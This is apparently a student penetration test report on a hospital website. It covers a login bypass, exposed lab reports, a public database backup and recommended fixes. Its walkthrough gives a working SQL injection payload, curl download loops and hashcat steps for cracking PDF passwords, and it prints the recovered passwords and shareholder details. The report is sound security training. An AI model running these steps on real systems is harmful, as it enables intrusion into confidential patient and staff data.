# NETWORKWALKS-B084L-WK4-MEDIROZA-SECURITY-ASSESSMENT
Week 4 cybersecurity project documenting an educational web application security assessment, vulnerability analysis and remediation recommendations.
Penetration Test Report
Mediroza General Hospital: medirozahospital.com
Item	Detail
Client	Mediroza General Hospital
Target	https://medirozahospital.com (public website, patient portal, staff directory and /old/ folder)
Engagement	Black-box penetration test and vulnerability assessment (5 days)
Tester	[Tester name], Networkwalks Batch B083, Week 4
Report date	26 November 2026
Version	1.0, for instructor review
Classification	Confidential. Contains findings about personal and financial data.

How to read this report.  Section 1 is a plain-language summary for managers. Section 2 explains how the test was done. Section 3 is a step-by-step guide that someone can follow to repeat the test. Section 4 lists each finding with its evidence and fix. Sections 5 and 6 rate the risks and give priorities. Appendices explain technical terms, list evidence files and record corrections made to earlier working notes.

 
Contents
1. Executive summary
2. Scope and methodology
3. Step-by-step walkthrough
4. Findings
5. Risk ratings
6. Recommendations and remediation
7. Conclusion
Appendix A: Evidence index
Appendix B: Glossary
Appendix C: Data handling and redaction
Appendix D: Corrections to earlier working notes
Appendix E: Script used to summarise the database backup
 
1. Executive summary
Networkwalks tested the public website of Mediroza General Hospital (medirozahospital.com) from the outside, with no login details. The goal was to find weaknesses an attacker could use, prove what they allow, and recommend fixes.
Overall risk: CRITICAL.  An attacker with no account could read confidential patient lab reports, download a database backup containing staff salaries and national ID numbers, and read shareholder ownership details. Each step used freely available tools.

What we found
•	Login bypass. The patient portal login can be bypassed with one crafted username. No password is needed.
•	Patient records exposed. After the bypass, three patient lab reports could be downloaded.
•	Weak passwords on the reports. The three reports were protected by 123456, password and !@#$%^&. All three were recovered from a public word list.
•	Staff and shareholder data exposed. A database backup in a public folder (/old/) contained 30 staff records, including salaries and national ID numbers, and 10 shareholder records.
•	Public folder listings. The /patient/, /staff/ and /old/ folders list their files to anyone, which revealed the backup and the portal's internal files.
Key figures
Measure	Result
Findings	9 in total: 4 Critical, 2 High, 2 Medium, 1 Low
Patient lab reports reached	3 (each for a different patient)
Staff records in the backup	30 (salary range R19,000 to R160,000 per month)
Shareholder records in the backup	10 (ownership totals 100%)
Passwords recovered	3 of 3 patient report passwords

Most urgent actions
•	Remove the database backup from /old/ and restrict access to that folder today.
•	Disable the patient portal download function, or the whole portal, until the login bypass is fixed.
•	Reset every patient-portal and staff password, and rotate any credentials found in the backup.
•	Turn off directory listings on /patient/, /staff/ and /old/.
•	Brief the hospital's Information Officer now, so they can assess notification duties under the Protection of Personal Information Act (POPIA).
 
2. Scope and methodology
2.1 Scope
Item	Detail
Target	https://medirozahospital.com, including the patient portal (/patient/), staff directory (/staff/) and the /old/ folder
Type	Black-box. No usernames, passwords or internal access were supplied.
Authorisation	The engagement brief states that the client gave written authorisation for security testing of its web infrastructure.
Rules	Testing limited to the target domain. No social engineering. No denial-of-service. No testing outside the agreed scope.
Dates	All observations were recorded on 26 November 2026.

2.2 Approach
Phase	What we did
1. Reconnaissance	Read public files (robots.txt, sitemap), response headers and folder listings to map the site.
2. Analysis	Tested how the login handled normal and malformed input and how each area responded when accessed without login.
3. Exploitation	Used the login weakness to reach the restricted patient area and retrieve the three lab reports.
4. Data analysis	Examined the PDFs' encryption, recovered their passwords, decrypted them, and checked file properties.
5. Backup review	Verified the database backup's fingerprint and structure, and summarised the sensitive tables without copying individual records.
6. Reporting	Recorded findings, evidence fingerprints and remediation advice.

2.3 Tools
Tool	Purpose
curl	Sends web requests and reads responses
Firefox with Burp Suite	Inspects browser traffic during setup and login analysis
exiftool	Reads PDF properties and metadata
qpdf	Checks PDF encryption and removes it once the password is known
pdf2john	Extracts password hashes from PDF files
John the Ripper	Attempted password cracking; did not load the hash (see the troubleshooting log in section 3)
hashcat (mode 10500)	Recovers PDF 1.4 to 1.6 (RC4) passwords from a word list
rockyou.txt	Public word list of common passwords used for the cracking
pdftotext	Reads text from decrypted PDFs
sha256sum	Records file fingerprints so evidence can be verified later
Python 3	Summarises the database backup's tables

2.4 Limitations
•	No credentials were supplied, so authenticated testing was limited to the bypass route.
•	Testing concentrated on the patient portal, the staff folder and /old/. Other pages were not tested in depth.
•	Not tested: account lockout, rate limiting, cross-site request forgery, other input fields and server configuration beyond HTTP responses.
•	The database backup was analysed from the copy downloaded during testing. The original file was not changed.
•	Patient and staff personal data is summarised and redacted in this report.
•	The backup's file size (6,346 bytes) and the /old/ folder listing were re-confirmed on 26 November 2026 (screenshots in section 4).
 
3. Step-by-step walkthrough
Who this section is for.  This walkthrough lets a reviewer repeat each step. Use it only against systems you are authorised to test. Run each command in order. The expected result is given under each step.

Milestone 1: Initial access
Step 1: Map the public website
curl -i https://medirozahospital.com/robots.txt
curl -i https://medirozahospital.com/sitemap.xml
curl -I https://medirozahospital.com
Expected: robots.txt lists /patient/, /staff/ and /old/. The sitemap lists four public pages. The headers show the LiteSpeed web server.
Step 2: Check the restricted folders
curl -i https://medirozahospital.com/patient/
curl -i https://medirozahospital.com/staff/
curl -i https://medirozahospital.com/old/
Expected: HTTP 200 and an 'Index of' page for each folder. /patient/reports/ returns HTTP 403, so the reports folder is closed to direct listing.
Step 3: Study the login behaviour
curl -s -i -X POST https://medirozahospital.com/patient/login.php \
  --data-urlencode "username=admin" --data-urlencode "password=x"
Expected: 'Incorrect password'. That message means the username 'admin' exists. Next, enter a single quote as the username. Expected: a MySQL syntax error on the page. This is a harmless probe that shows user input reaches the database unchecked.
Step 4: Bypass the login
curl -s -i -c cookies.txt -X POST https://medirozahospital.com/patient/login.php \
  --data-urlencode "username=admin'-- -" --data-urlencode "password=x"

curl -s -i -b cookies.txt https://medirozahospital.com/patient/portal.php
Expected: the login returns HTTP 302 to portal.php and sets a session cookie. The portal then returns HTTP 200 with the heading 'My lab reports' and three reports. The comment marker (-- -) makes the database ignore the password check.
Step 5: Download the three reports
for i in 1 2 3; do
  curl -s -b cookies.txt -o report-$i.pdf "https://medirozahospital.com/patient/download.php?id=$i"
done
file report-*.pdf
sha256sum report-*.pdf
Expected: each file is reported as a PDF document of one page. Record the hashes in Appendix A.
Milestone 2: Breaking the report encryption
Step 6: Identify the encryption
qpdf --show-encryption report-1.pdf
exiftool report-1.pdf
Expected: R = 3 and P = -4, which is the 'Standard V2.3 (128-bit)' handler. This is an old RC4-based scheme. The user password is not blank, so the file cannot be opened without one.
Step 7: Recover the password
pdf2john report-1.pdf > hash1.txt
sed 's/^report-1.pdf://' hash1.txt > h1.hash
hashcat -m 10500 h1.hash /usr/share/wordlists/rockyou.txt
hashcat -m 10500 h1.hash --show
Expected: hashcat finds the password, and --show prints the hash followed by ':123456'. Repeat for report-2.pdf and report-3.pdf. The results were 'password' and '!@#$%^&'.
Step 8: Confirm and decrypt
qpdf --check --password=123456 report-1.pdf
qpdf --password=123456 --decrypt report-1.pdf plain-1.pdf
pdftotext -layout plain-1.pdf - | head -40
Expected: qpdf reports 'User password = 123456'. The decrypted copy shows the report text. Do not share the decrypted text outside the authorised team, because it contains patient health information.
Milestone 3: Critical data exposure
Step 9: Read the file properties
exiftool -a -G1 plain-3.pdf
Expected: the Comments field reads 'DB backup moved to /old before site migration, do not delete', and the Author field shows an internal staff username. This note points to the database backup in /old/.
Step 10: Verify and analyse the database backup
sha256sum mediroza_db_backup_2019.sql
grep -n -i 'CREATE TABLE\|INSERT INTO' mediroza_db_backup_2019.sql | cut -c1-200
Expected: the SHA-256 is 15d8b49ae104b073d5b0a7289189bdc3940bbab96168e9bdac882ac59feed257. The grep shows two tables, 'staff' and 'shareholders', and their column lists. The summary script in Appendix E reports the aggregates.
Troubleshooting log
The following problems came up during testing. They are recorded so a reviewer can repeat the work without the same delays.
Problem	Cause	Fix
zsh: parse error near '&&'	A placeholder such as <path-from-above> was typed literally.	Use the real file path.
pdf2john.pl: command not found	This install provides 'pdf2john' without the .pl suffix.	Run pdf2john.
Hash file came out empty	The shell truncated the output file before the failing command ran.	Write hash output to a new file name, and check the file size after each step.
John: 'No password hashes loaded'	The cause was not fully established. John's PDF support was present.	Use hashcat mode 10500, which recovered all three passwords.
hashcat said 'hashfile is empty or corrupt'	The hash file had been emptied by the truncation problem above.	Regenerate the hash file, then run hashcat again.
qpdf: command not found	Not included in the base Kali install.	sudo apt install qpdf
Copying a folder to the WebDAV share failed	The share does not allow creating subfolders.	Zip the folder and copy the archive.
Salary maximum read as R85 billion	An escaped apostrophe in a staff name ('O''Connor') shifted the column values.	Parse escaped apostrophes correctly. The corrected maximum is R160,000.

 
4. Findings
Findings are listed from most to least severe. Each one gives the affected location, how it was found, the evidence, the impact and what to do. Screenshot placeholders show where evidence images should be inserted before submission.
F-01: SQL injection authentication bypass on the patient login
Item	Detail
Severity	Critical
Location	https://medirozahospital.com/patient/login.php (field: username)
Type	SQL injection (authentication bypass)
Access gained	Patient portal session, without a password
Status	Confirmed

What it is
The login form places the username straight into a database query. A username containing a quote and a SQL comment ends the query early, so the password check never runs.
How it was found
•	A normal login with the username 'admin' returned 'Incorrect password', which showed that the account exists.
•	A single quote in the username returned a raw MySQL error, which showed that input reaches the database.
•	The username admin'-- - with any password returned a redirect to the portal, and the portal then listed the lab reports.
Evidence
•	HTTP 302 to portal.php after the bypass request, with a session cookie set.
•	HTTP 200 for portal.php with the heading 'My lab reports' and three reports.
•	Error text: 'Warning: mysqli_query(): You have an error in your SQL syntax'.
 
Figure: the bypass request returns HTTP 302 to portal.php (Kali terminal).
 
Figure: the portal returns HTTP 200 with a session-only response.
Impact
Anyone can enter the patient portal without a password. This exposes patient health information and could allow the attacker to read or change other database records.
Recommendation
•	Use parameterised queries (prepared statements) for every database call, including the login.
•	Validate and limit the length and character set of all user input.
•	Run the application's database user with the least privilege it needs.
•	Require multi-factor authentication for patient portal access.
•	Review every other database query in the application for the same pattern.
F-02: Patient lab reports downloadable without checking the patient
Item	Detail
Severity	Critical
Location	https://medirozahospital.com/patient/download.php?id=1, 2 and 3; /patient/portal.php
Type	Broken access control (missing per-record authorisation)
Status	Confirmed for the three reports tested

What it is
The download handler returns a report when given a simple numeric ID. It does not appear to check that the report belongs to the person logged in.
How it was found
•	After the bypass in F-01, the portal listed three reports.
•	Changing the id parameter to 1, 2 and 3 returned three separate PDF files.
•	The three reports belong to three different patients, and all three were listed in one session. That shows the portal does not limit reports to one patient.
Evidence
•	download.php?id=1, 2 and 3 each returned a PDF (confirmed with the file command).
•	SHA-256 hashes of the three files are in Appendix A.
 
Figure: the authenticated portal lists three reports, each for a different patient.
 
Figure: the three downloads are PDF documents, with their SHA-256 hashes.
Impact
Any logged-in user, including one who entered through F-01, can read the lab results of other patients. This breaches patient confidentiality and creates POPIA exposure.
Recommendation
•	Check, on the server, that the logged-in patient owns each report before returning it.
•	Replace sequential IDs with random, non-guessable identifiers.
•	Log every report access, and alert on unusual volumes.
F-03: Public database backup exposes staff salaries, national ID numbers and shareholder data
Item	Detail
Severity	Critical
Location	https://medirozahospital.com/old/mediroza_db_backup_2019.sql
Type	Sensitive file in a publicly accessible folder
Access required	None (no login)
Status	Confirmed: the file downloads without login and its structure was verified

What it is
A full SQL database backup sits in a public folder. Anyone who knows or guesses the file name can download it. The file contains two tables with personal and financial data.
How it was found
•	The /old/ folder listing shows the backup file name.
•	The file downloads without login. Its SHA-256 hash was recorded.
•	A grep for table definitions confirmed the 'staff' and 'shareholders' tables.
Data exposed (summarised; individual records not reproduced)
•	Staff table, 30 records: full names, job titles, departments, email addresses, phone numbers, national ID numbers, monthly salary in ZAR, and join dates.
•	Shareholders table, 10 records: shareholder names, ownership percentage, shares held and share class (ordinary or preferential).
Staff salary summary
Across 30 staff: lowest R19,000 per month, highest R160,000 per month, mean R67,566.67 per month. Breakdown by department:
Department	Staff	Mean monthly salary (ZAR)
Administration	1	21,000.00
Cardiology	2	83,500.00
Diagnostics Lab	3	71,333.33
Emergency & Trauma	2	54,000.00
Finance	2	90,500.00
Front Office	1	19,000.00
Human Resources	2	64,000.00
IT	2	52,000.00
Internal Medicine	1	128,000.00
Management	1	160,000.00
Operations	2	39,500.00
Pediatrics	2	75,500.00
Pharmacy	2	43,500.00
Radiology	3	72,333.33
Rehabilitation	1	48,000.00
Supply Chain	1	38,000.00
Theatre	2	88,500.00
Shareholder details
Ownership totals 100%.
Shareholder	Ownership	Shares held	Share class
Dr. Rajesh Naidoo	18%	180,000	Ordinary
Cedar Health Holdings (Pty) Ltd	15%	150,000	Ordinary
Dr. Johan van der Merwe	12%	120,000	Ordinary
Reddy Family Trust	11%	110,000	Ordinary
Thabo Molefe	10%	100,000	Ordinary
Sarah Botha	9%	90,000	Ordinary
Dr. Ahmed Kara	8%	80,000	Preferential
Naledi Zulu	7%	70,000	Ordinary
Michael Roberts	6%	60,000	Ordinary
Dr. Vikram Chetty	4%	40,000	Preferential
Evidence
•	SHA-256 of mediroza_db_backup_2019.sql: 15d8b49ae104b073d5b0a7289189bdc3940bbab96168e9bdac882ac59feed257 (matches the recorded hash).
•	Table definitions: 'staff' at line 15 and 'shareholders' at line 69 of the backup file.
•	Column lists confirm the sensitive fields listed above.
•	The same file also turned up in the metadata of report-3.pdf (see F-07).
 
Figure: the size of the backup (6,346 bytes) and the /old/ listing that names it.
 
Figure: the table definitions for staff and shareholders.
 
Figure: the download, file type and SHA-256 of the backup.
Impact
Staff salaries and national ID numbers together make identity theft and targeted fraud much easier. Employees could be harmed, and the hospital faces serious POPIA exposure. The shareholder details reveal corporate ownership that should be confidential.
Recommendation
•	Take the backup off the public web server today, and restrict the /old/ folder.
•	Check the server's access logs to find who downloaded the file and when.
•	Check whether the backup contains database or system passwords. If it does, rotate them.
•	Store backups outside the web root, encrypt them, and restrict who can read them.
•	Assess notification duties under POPIA with the Information Officer.
F-04: Patient lab reports protected by trivially guessable passwords
Item	Detail
Severity	Critical
Location	The three patient lab reports (report-1, report-2 and report-3)
Type	Weak authentication for file encryption
Status	Confirmed: all three passwords recovered

What it is
Each report is encrypted with a password. The passwords were common words or number sequences, so they fell to a standard public word list.
How it was found
•	Password hashes were extracted from each PDF with pdf2john.
•	hashcat (mode 10500) tried the rockyou.txt word list. The three passwords were found immediately.
•	qpdf confirmed each password opens the file as the user password.
Recovered passwords
Report	Recovered password
report-1.pdf	123456
report-2.pdf	password
report-3.pdf	!@#$%^&

Evidence
•	hashcat output showing each hash and its password.
•	qpdf --check output showing 'User password = ...' for each file.
 
Figure: hashcat --show output for the three reports, giving the recovered password for each.
Impact
The passwords protect nothing. Anyone who obtains a report file, for example through F-02, can read it in seconds.
Recommendation
•	Use long, random, unique passwords, or better, do not use file passwords as the access control at all.
•	Send any file password through a separate channel from the file.
•	Enforce a password policy that blocks common words and sequences.
•	Change the three report passwords now, since they are in this report.
F-05: Lab reports use a weak encryption method (RC4, 128-bit)
Item	Detail
Severity	High
Location	The three patient lab reports
Type	Weak cryptography
Status	Confirmed by qpdf and exiftool

What it is
The PDFs use the 'Standard V2.3 (128-bit)' security handler, revision 3. It is based on RC4, an old cipher now considered weak, and it lets attackers test passwords quickly.
How it was found
•	qpdf --show-encryption reports R = 3 and P = -4.
•	exiftool reports 'Standard V2.3 (128-bit)'.
Impact
Offline password guessing runs quickly. hashcat tested about 21,600 guesses per second on an ordinary laptop CPU, which made F-04 fast to exploit.
Recommendation
•	Encrypt documents with AES-256 (PDF 2.0 or AES-256 security handler).
•	Avoid file-level encryption as the main protection for sensitive records. Serve them through an authenticated portal instead.
F-06: Directory listing enabled on /patient/, /staff/ and /old/
Item	Detail
Severity	High
Location	https://medirozahospital.com/patient/, /staff/ and /old/
Type	Information disclosure (directory indexing)
Status	Confirmed for /patient/, /staff/ and /old/.

What it is
The web server automatically lists the files in a folder when no index page exists. Anyone can see those file names, sizes and dates.
What the listings reveal
•	/patient/: download.php, portal.php, login.php, logout.php, error_log (about 251 KB) and a reports/ folder.
•	/staff/: login.php, which points to a separate staff login.
•	/old/: the database backup file name (see F-03).
Impact
The listings map the application for an attacker and led directly to the backup in F-03. The error_log file may contain internal details; a direct request returned HTTP 403, so its contents were not reviewed.
Recommendation
•	Turn off directory indexing in the web server configuration for every folder.
•	Add an index page or a deny rule to each sensitive folder.
•	Move logs and backups outside the web root.
F-07: Internal notes and staff usernames in PDF metadata
Item	Detail
Severity	Medium
Location	report-3.pdf (metadata); the same pattern appears in other reports
Type	Information disclosure (document properties)
Status	Confirmed

What it is
Documents carry hidden properties such as author, comments and keywords. Report-3's properties contain an internal note and a staff username.
Evidence
•	Comments: 'DB backup moved to /old before site migration, do not delete'.
•	Author: an internal staff username.
•	Creator 'Mediroza CMS 1.4.2' and Producer 'Mediroza Lab Reporting Module' reveal internal software names.
 
Figure: exiftool output for report-3.pdf showing the Comments note and the Author field.
Impact
The note points attackers straight to the exposed backup (F-03). The staff username can be used for targeted phishing or password guessing.
Recommendation
•	Strip document metadata before any file leaves the system.
•	Keep internal notes in the ticketing system, not in document properties.
•	Review the metadata of all lab report templates.
F-08: SQL error messages shown to users
Item	Detail
Severity	Medium
Location	https://medirozahospital.com/patient/login.php
Type	Error handling and information disclosure
Status	Confirmed

What it is
A single quote in the username produced a raw database error on the page. The message names the database type and the PHP function used.
Impact
The message confirms that the form is injectable and shows the backend technology, which helps an attacker refine F-01.
 
Figure: the Burp Repeater response showing the MySQL error text for a quoted username.
Recommendation
•	Show a generic error page to users, and log the details on the server only.
•	Turn off PHP error display in production (display_errors = Off).
F-09: Technology and path disclosure
Item	Detail
Severity	Low
Location	Whole website (response headers, page source, robots.txt)
Type	Information disclosure
Status	Confirmed

What it is
Responses reveal the PHP version (X-Powered-By: PHP/8.2.36), the server (LiteSpeed) and the CMS (Mediroza CMS 1.4.2 in the page's generator tag). robots.txt lists the sensitive folders.
Impact
Versions help attackers look up known vulnerabilities. On its own this is low risk. robots.txt does not hide folders; it only asks search engines to skip them.
Recommendation
•	Remove the X-Powered-By header (expose_php = Off) and the generator tag.
•	Keep the server, PHP and CMS patched.
•	Do not rely on robots.txt to protect sensitive areas.
Observations (not rated)
•	The portal and download pages correctly redirect unauthenticated visitors to the login page (HTTP 302). This is a positive control, but it is undone by F-01.
•	The staff login (/staff/login.php) is exposed. It was not tested for injection in depth and should receive the same checks as the patient login.
•	The error_log file is listed publicly. Direct access returns HTTP 403, so the file was not examined.
 
5. Risk ratings
Each finding is rated on two questions. Likelihood asks how easily an attacker could do it. Impact asks how much harm it would cause to patients, staff, the hospital or its finances. The severity combines the two.
ID	Finding	Likelihood	Impact	Severity	Reason
F-01	SQL injection login bypass	High	Critical	Critical	Public login, one request, no skill beyond a tutorial
F-02	Reports downloadable without patient check	High	Critical	Critical	Works once inside; exposes several patients
F-03	Public database backup	High	Critical	Critical	No login; salary, ID and shareholder data
F-04	Guessable report passwords	High	High	Critical	Passwords fall in seconds; reports are sensitive
F-05	RC4 encryption on reports	Medium	High	High	Requires offline cracking, but it is fast
F-06	Directory listings	High	High	High	Gives attackers the file map that leads to F-03
F-07	Internal notes in metadata	Medium	Medium	Medium	Points to F-03 and a staff account
F-08	SQL error messages	High	Low	Medium	Confirms injection; little harm alone
F-09	Technology disclosure	High	Low	Low	Versions aid research; no direct harm

6. Recommendations and remediation
The actions are grouped by urgency. The 'Fixes' column links each action to the findings it addresses.
#	Action	Fixes	Priority
1	Remove the database backup from /old/ and restrict that folder.	F-03, F-06	Immediate (24 hours)
2	Disable the patient portal download function, or the portal, until F-01 and F-02 are fixed.	F-01, F-02	Immediate (24 hours)
3	Reset all patient portal and staff passwords. Rotate any credentials found in the backup.	F-01, F-03, F-04	Immediate (24 hours)
4	Turn off directory listings on /patient/, /staff/ and /old/.	F-06	Immediate (24 hours)
5	Check server logs for who accessed the backup and the reports, and when.	F-02, F-03	Immediate (24 hours)
6	Brief the Information Officer and assess notification duties under POPIA section 22. Take legal advice.	F-02, F-03, F-04	Immediate (24 hours)
7	Replace the login query with parameterised queries. Review all other database queries.	F-01, F-08	Short term (30 days)
8	Check that the logged-in patient owns each report before returning it. Use random identifiers.	F-02	Short term (30 days)
9	Re-issue the lab reports with AES-256 encryption and strong, separately sent passwords. Serve them through the portal.	F-04, F-05	Short term (30 days)
10	Strip document metadata and keep internal notes out of files.	F-07	Short term (30 days)
11	Show generic error pages. Turn off PHP error display. Remove version headers.	F-08, F-09	Short term (30 days)
12	Store backups off the web server, encrypted, with access logging.	F-03	Long term (6 months)
13	Add a secure development process, with code review and security testing after every change.	All	Long term (6 months)
14	Monitor the portal and database for SQL errors and unusual download volumes.	F-01, F-02	Long term (6 months)
15	Retest after the fixes are in place, to confirm each finding is closed.	All	Long term (6 months)

7. Conclusion
The website's patient portal and its supporting files expose confidential patient, staff and corporate data to anyone on the internet. The most serious problems are simple to exploit and simple to fix: a single login flaw, a public backup, and weak file passwords. We recommend the immediate actions in section 6 today, followed by the short-term fixes and a retest once they are complete.
 
Appendix A: Evidence index
Item	File	SHA-256	Notes
Patient report 1 (encrypted, as downloaded)	report-1.pdf	ceb0a84ad92f811c281f5cdb6dd207686c80a1f7c17552a08282461c7df99d86	Password 123456
Patient report 2 (encrypted, as downloaded)	report-2.pdf	0358b28270cc5b495df3ed5f98ed371510deaadcaa8256e6158837642d67a1b2	Password password
Patient report 3 (encrypted, as downloaded)	report-3.pdf	fb4ec0e38b5ad4647543cdb60d81224adf05b77d6ebd24cddbc2df6d510fd403	Password !@#$%^&
Database backup	mediroza_db_backup_2019.sql	15d8b49ae104b073d5b0a7289189bdc3940bbab96168e9bdac882ac59feed257	Two identical copies found; hashes match. Size 6,346 bytes confirmed.
Decrypted report 1	M2/plain-1.pdf	d3919358294f42792027053d71e059718aad731a61bc122d75d0bf2ab45f8ba2	Decrypted with 123456. Contains patient health information.
Decrypted report 2	M2/plain-2.pdf	8a7d1798e106f641441c125169faa5fb6a981d1fab131e6783818b539fb52b43	Decrypted with password. Contains patient health information.
Decrypted report 3	M2/plain-3.pdf	c22a9a91778cdc90e224671bdf041267cd900fcf6dec352bb836dfdfb27307cd	Decrypted with !@#$%^&. Contains patient health information.

Screenshots to add before submission: the bypass request and portal page (F-01); the three downloads (F-02); the /old/ listing and backup download (F-03, F-06); hashcat results (F-04); exiftool output for report-3 (F-07).
Appendix B: Glossary
Term	Plain-language meaning
Black-box test	A test in which the tester has no inside knowledge or login, just as an outside attacker would.
SQL injection	Typing database commands into a form field so the database runs them. Caused by putting user input directly into database queries.
Authentication bypass	Getting past a login without knowing the password.
Broken access control	A system that lets a user see or change data that belongs to someone else.
Directory listing	A web page that shows every file in a folder, when no index page exists.
Hash	A fixed-length fingerprint of data. Used here to check that a file is unchanged, and as the form a password is stored or tested in.
SHA-256	A widely used hash function. Two identical files give the same SHA-256 value.
RC4 and AES	Encryption methods. RC4 is old and weak. AES-256 is the current standard.
Metadata	Hidden properties stored in a file, such as author, title and comments.
Word list	A file of common passwords used to guess a password quickly.
POPIA	South Africa's Protection of Personal Information Act. Section 22 sets out duties to notify the regulator and affected people after a security breach.

Appendix C: Data handling and redaction
•	Patient names, identifiers, dates of birth, health results and referring doctors are not reproduced in this report.
•	Staff individual salaries and national ID numbers are not reproduced. Only summary figures by department appear.
•	Shareholder names and ownership are shown because the engagement brief asks for them. Treat this section as confidential.
•	Passwords recovered from the reports are shown as evidence. Change them as soon as the report is read.
•	The decrypted reports and the backup should be kept in an access-restricted location and deleted when the engagement closes.
Appendix D: Corrections to earlier working notes
•	The department count is 17, not 18 as an earlier message said. The 30 staff are spread across those 17 departments.
•	The salary maximum of R85 billion in an earlier parsing run was an error caused by an escaped apostrophe in a staff name. The corrected maximum is R160,000.
•	The backup finding's severity is now Critical throughout. Earlier drafts used 'Potentially Critical' and 'High'.
•	Duplicate finding headings in the working document are consolidated in this report.
•	The backup's file size (6,346 bytes) and the /old/ folder listing were re-confirmed on 26 November 2026, with screenshots.
Appendix E: Script used to summarise the database backup
Run in Kali. Prints aggregate figures and the shareholder table only; individual staff records are not printed.
import re
p = '/home/kwamevaughan/Mediroza-Evidence/Milestone-3/mediroza_db_backup_2019.sql'
s = open(p, encoding='utf-8', errors='replace').read()
def rows(table):
    i = s.index(f"INSERT INTO `{table}`")
    end = s.index(';\n', i)
    out = []
    for line in s[i:end].splitlines():
        line = line.strip()
        if not line.startswith('('):
            continue
        inner = line[1:line.rindex(')')]
        vals = re.findall(r"'((?:[^']|'')*)'|(NULL|-?[\d.]+)", inner)
        out.append([(a.replace("''", "'") if a else b) for a, b in vals])
    return out
staff = rows('staff')
sal = [float(r[7]) for r in staff]
print('staff:', len(staff), 'min/max/mean:', min(sal), max(sal), round(sum(sal)/len(sal), 2))
sh = rows('shareholders')
print('shareholders:', len(sh), 'total %:', sum(float(r[2]) for r in sh))
